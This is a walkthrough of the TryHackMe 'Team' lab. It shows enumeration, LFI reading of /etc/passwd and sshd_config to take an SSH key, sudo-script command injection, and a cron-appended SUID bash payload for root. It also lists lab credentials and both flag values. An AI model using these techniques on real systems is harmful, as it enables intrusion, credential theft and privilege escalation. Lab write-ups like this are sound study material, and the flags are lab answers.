# Team — TryHackMe

**Room:** [Team](https://tryhackme.com/room/teamcw)  
**Difficulty:** Easy  
**Status:** Done  
**Date:** 2026-12-20  
**Target:** `10.112.161.52`  
**Attacker tun0:** `192.168.132.73`

---

## Summary

Full chain: **FTP creds from web script → FTP hint → `dev.team.thm` LFI → SSH key from `sshd_config` → `dale` → `sudo admin_checks` command injection → `gyles` → cron backup script → root**.

---

## 1. Enumeration

```bash
sudo nmap -sV 10.112.161.52
```

Open ports: `21/tcp (ftp)`, `22/tcp (ssh)`, `80/tcp (http)`.

Added `team.thm` to `/etc/hosts` (hint in `index.html` title):

```bash
echo "10.112.161.52 team.thm" | sudo tee -a /etc/hosts
```

Gobuster:

```bash
gobuster dir -u http://team.thm/ -w /usr/share/wordlists/dirb/common.txt -t 50
```

Found `/scripts/`, `robots.txt` → user `dale`.

---

## 2. FTP Credentials from `script.old`

```bash
curl -s http://team.thm/scripts/script.txt
curl -s http://team.thm/scripts/script.old
```

In `script.old` found FTP creds: `ftpuser:T3@m$h@r3`.

FTP login:

```bash
ftp 10.112.161.52
passive
cd workshare
get New_site.txt
```

`New_site.txt` hint: `dev.team.thm` and that `id_rsa` was copied into the relevant config file (`sshd_config`).

---

## 3. LFI on `dev.team.thm`

```bash
echo "10.112.161.52 dev.team.thm" | sudo tee -a /etc/hosts
curl "http://dev.team.thm/script.php?page=/etc/passwd"
curl "http://dev.team.thm/script.php?page=/etc/ssh/sshd_config"
```

In `sshd_config` (commented block `#Dale id_rsa`) found the private SSH key for `dale`.

Saved key to `dale_id_rsa`, removed `#`, `chmod 600`.

---

## 4. SSH as `dale`

```bash
ssh -i dale_id_rsa dale@10.112.161.52
cat /home/dale/user.txt
```

---

## 5. `dale` → `gyles` (command injection)

```bash
sudo -l
# (gyles) NOPASSWD: /home/gyles/admin_checks
cat /home/gyles/admin_checks
```

The script uses `$error` unquoted in `$error 2>/dev/null`, allowing command injection.

```bash
sudo -u gyles /home/gyles/admin_checks
# Enter name: test
# Enter 'date': /bin/bash
whoami  # gyles
```

---

## 6. `gyles` → `root` (cron + writable backup script)

```bash
groups
# gyles lxd editors admin
ls -la /opt/admin_stuff
cat /opt/admin_stuff/script.sh
```

The script sets `main_site="/usr/local/bin/main_backup.sh"` and runs every minute via cron. `/usr/local/bin/main_backup.sh` is writable by `gyles`.

Append SUID bash payload:

```bash
echo 'cp /bin/bash /tmp/rootbash && chmod +s /tmp/rootbash' >> /usr/local/bin/main_backup.sh
sleep 60
tmp/rootbash -p
whoami  # root
cat /root/root.txt
```

---

## Flags

| Flag | Value |
|---|---|
| user.txt | `THM{6Y0TXHz7c2d}` |
| root.txt | `THM{fhqbznavfonq}` |

![user flag](screenshots/user.png)
![root flag](screenshots/root.png)

---

## Key Takeaways

- Web scripts (`script.old`) can leak FTP credentials.
- FTP `New_site.txt` hints at subdomain and SSH key location.
- LFI in `script.php?page=` → read `/etc/ssh/sshd_config` → steal `id_rsa`.
- `sudo` script with unquoted variable → command injection.
- Writable cron backup script → SUID bash → root.
